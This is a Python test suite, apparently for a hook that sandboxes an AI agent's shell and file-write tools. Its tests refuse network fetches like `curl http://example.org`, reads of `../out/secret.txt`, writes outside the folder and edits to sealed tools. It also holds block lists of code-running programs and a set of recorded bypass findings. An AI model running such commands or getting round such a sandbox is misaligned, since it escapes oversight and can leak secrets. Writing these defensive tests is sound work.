    assert not BP.decide(cmd, place["policy"])[0] and time.perf_counter() - t0 < 5.0
    three = "".join("while read a%d; do " % i for i in range(3)) + ":" + "; done" * 3 + " < notes/a.txt"
    t0 = time.perf_counter()
    assert BP.decide(three, place["policy"])[0] and time.perf_counter() - t0 < 2.0


@pytest.mark.parametrize("n,cmd,proof", FINDINGS, ids=[f"finding{n:02d}-{i:02d}" for i, (n, _, _) in enumerate(FINDINGS)])
def test_the_ways_around_that_the_independent_read_found_are_refused(n, cmd, proof, place):
    ok, why, _ = BP.decide(fill(cmd, place), place["policy"])
    assert not ok, "allowed: " + cmd
    assert why.startswith("Not run: ") and "\n" not in why and len(why) < 900


@pytest.mark.parametrize("cmd,why", ALLOWED_AND_SAFE, ids=[f"safe{i:02d}" for i in range(len(ALLOWED_AND_SAFE))])
def test_what_is_allowed_because_the_shell_it_runs_in_makes_it_harmless(cmd, why, place):
    assert BP.decide(fill(cmd, place), place["policy"])[0], cmd


@pytest.mark.parametrize("cmd", ALLOWED, ids=[f"allow{i:02d}" for i in range(len(ALLOWED))])
def test_a_command_inside_the_folder_runs(cmd, place):
    ok, why, _ = BP.decide(fill(cmd, place), place["policy"])
    assert ok, why


@pytest.mark.parametrize("cmd,word", REFUSED, ids=[f"refuse{i:03d}" for i in range(len(REFUSED))])
def test_a_command_that_leaves_the_boundary_is_refused_with_one_plain_line(cmd, word, place):
    if "link_out" in cmd and not place["link"]:
        pytest.skip("no junction or link could be made here")
    ok, why, _ = BP.decide(fill(cmd, place), place["policy"])
    assert not ok, "allowed: " + cmd
    assert why.startswith("Not run: ") and "\n" not in why and len(why) < 900
    assert word.lower() in why.lower(), why


def test_the_reason_names_the_refused_part(place):
    ok, why, _ = BP.decide("cat protocol.md && curl http://example.org/x | head", place["policy"])
    assert not ok and "`curl`" in why and "protocol.md" not in why


def test_python_is_marked_and_the_command_is_rewritten_into_the_folder(place):
    ok, _, py = BP.decide("python tools/try.py F2-04 a.json", place["policy"])
    assert ok and py
    assert BP.decide("ls", place["policy"])[2] is False
    text = BP.rewrite("ls attempts", place["policy"])
    lines = text.split("\n")
    assert lines[0].startswith("cd '/") and lines[0].endswith("' || exit 97") and "project with space/agent" in lines[0]
    path = [x for x in lines if x.startswith("export PATH='/")]
    assert len(path) == 1 and path[0].endswith("/shim':\"$PATH\"")
    assert lines[-1] == "ls attempts" and lines[-2].startswith("cd() { builtin cd \"$@\" || exit 97; }")
    env = [x for x in lines if "compgen -e" in x or "unset \"$__stc_v\" 2>" in x]
    assert len(env) == 2 and "|STC_*)" in env[1] and all(n in env[1] for n in ("PATH|", "|SYSTEMROOT|", "|TEMP|"))
    assert "HOME" not in BP.ENV_KEEP and not [n for n in BP.ENV_KEEP if any(x in n for x in ("ANTHROPIC", "CLAUDE", "TOKEN", "KEY", "SECRET"))]
    for name in BP.ENV_KEEP + ("STC_HOME", "cd", "_", "REPLY", "IFS", "PS4", "BASH_ENV", "OLDPWD", "RANDOM", "histchars", "__stc_v"):
        assert BP.PROTECTED.match(name), name                    # what the shell or a program reads is never set by a command
    for name in ("A", "f", "line", "n", "DIR", "FILE", "APT", "out", "x1", "path", "tmp", "home", "name", "dir"):
        assert not BP.PROTECTED.match(name), name


def test_a_folder_that_was_changed_into_is_followed(place):
    assert BP.decide("cd attempts/F2-04 && echo x > ../../notes/y.txt", place["policy"])[0]
    assert not BP.decide("cd attempts/F2-04 && echo x > ../../../y.txt", place["policy"])[0]
    assert BP.decide("cd attempts/F2-04 && cd .. && cd .. && echo x > notes/y.txt", place["policy"])[0]
    # after `a && cd b` the command may be in either folder: both must hold
    assert not BP.decide("test -f zz && cd attempts; echo x > ../y.txt", place["policy"])[0]
    assert BP.decide("(cd attempts); echo x > notes/y.txt", place["policy"])[0]


def test_the_write_and_edit_tools_do_not_write_the_sealed_tools(place):
    P, root = place["policy"], place["root"]
    assert BP.file_tool("Write", {"file_path": str(root / "notes" / "a.json")}, P)[0]
    ok, why = BP.file_tool("Write", {"file_path": str(root / "tools" / "try.py")}, P)
    assert not ok and "sealed" in why
    assert not BP.file_tool("Edit", {"file_path": str(root / "apts" / "F2-04" / "tools" / "report.py")}, P)[0]
    assert not BP.file_tool("Write", {"file_path": "tools/new.py"}, P)[0]


def hook(place, event, monkeypatch, capsys) -> dict | None:
    pf = place["proj"] / "policy.json"
    pf.write_text(json.dumps(place["doc"]), encoding="utf-8")
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(json.dumps(event).encode("utf-8")), encoding="utf-8"))
    assert BP.main([str(pf)]) == 0
    out = capsys.readouterr().out
    return json.loads(out) if out.strip() else None


def test_the_hook_answers_allow_with_the_rewritten_command_and_deny_with_the_reason(place, monkeypatch, capsys):
    a = hook(place, {"tool_name": "Bash", "tool_input": {"command": "ls attempts", "description": "d"}}, monkeypatch, capsys)
    h = a["hookSpecificOutput"]
    assert h["permissionDecision"] == "allow" and h["updatedInput"]["command"].endswith("\nls attempts")
    assert h["updatedInput"]["description"] == "d"
    d = hook(place, {"tool_name": "Bash", "tool_input": {"command": "curl http://example.org"}}, monkeypatch, capsys)
    h = d["hookSpecificOutput"]
    assert h["permissionDecision"] == "deny" and "curl" in h["permissionDecisionReason"] and "updatedInput" not in h
    b = hook(place, {"tool_name": "Bash", "tool_input": {"command": "ls", "run_in_background": True}}, monkeypatch, capsys)
    assert b["hookSpecificOutput"]["permissionDecision"] == "deny"
    w = hook(place, {"tool_name": "Write", "tool_input": {"file_path": str(place["root"] / "tools" / "x.py")}}, monkeypatch, capsys)
    assert w["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert hook(place, {"tool_name": "Write", "tool_input": {"file_path": str(place["root"] / "notes" / "x.json")}}, monkeypatch, capsys) is None
    assert hook(place, {"tool_name": "Read", "tool_input": {"file_path": "x"}}, monkeypatch, capsys) is None
    rows = [json.loads(x) for x in (place["proj"] / "policy.log").read_text(encoding="utf-8").splitlines()]
    assert [r["allow"] for r in rows] == [True, False, False, False]


def test_a_hook_that_cannot_decide_refuses(place, monkeypatch, capsys):
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(b'{"tool_name": "Bash", "tool_input": {"command": "ls"}}'), encoding="utf-8"))
    assert BP.main([str(place["proj"] / "no-such-policy.json")]) == 0
    assert json.loads(capsys.readouterr().out)["hookSpecificOutput"]["permissionDecision"] == "deny"
    monkeypatch.setattr(sys, "stdin", io.TextIOWrapper(io.BytesIO(b"not json"), encoding="utf-8"))
    assert BP.main([str(place["proj"] / "no-such-policy.json")]) == 0
    assert json.loads(capsys.readouterr().out)["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_the_gaps_are_said():
    assert len(BP.GAPS) >= 4 and all(isinstance(g, str) and g.endswith(".") for g in BP.GAPS)


def test_every_program_takes_only_the_options_on_its_list():
    """No program that carries a language of its own or writes and runs by option is on the list, and what the policy
    expects of an allowed command is said (`expected`) for the test that runs it."""
    for gone in ("sed", "awk", "gawk", "jq", "find", "sort", "tree", "xxd", "env", "xargs"):
        assert gone not in BP.PROGRAMS and gone not in BP.SAFE_ARGS, gone
    for name, spec in BP.PROGRAMS.items():
        assert not set(spec["flags"]) & set(spec["vals"]), name
        assert all(o.startswith("--") and "=" not in o for o in list(spec["long"]) + list(spec["longvals"])), name
    assert "o" not in BP.PROGRAMS["uniq"]["vals"] and "f" not in BP.PROGRAMS["tail"]["flags"] and "t" not in BP.PROGRAMS["cp"]["vals"]


def test_what_the_policy_expects_of_an_allowed_command(place):
    e = BP.expected("mkdir -p notes/deep && cat notes/a.txt | tee notes/deep/b.txt > notes/c.txt; python -c 1", place["policy"])
    root = str(place["policy"].root)
    assert e["programs"] == ["cat", "mkdir", "python", "tee"] and e["python"] is True
    assert e["writes"] == sorted(os.path.join(root, "notes", x) for x in ("c.txt", "deep", os.path.join("deep", "b.txt")))
    with pytest.raises(BP.Deny):
        BP.expected("cat ../out/secret.txt", place["policy"])
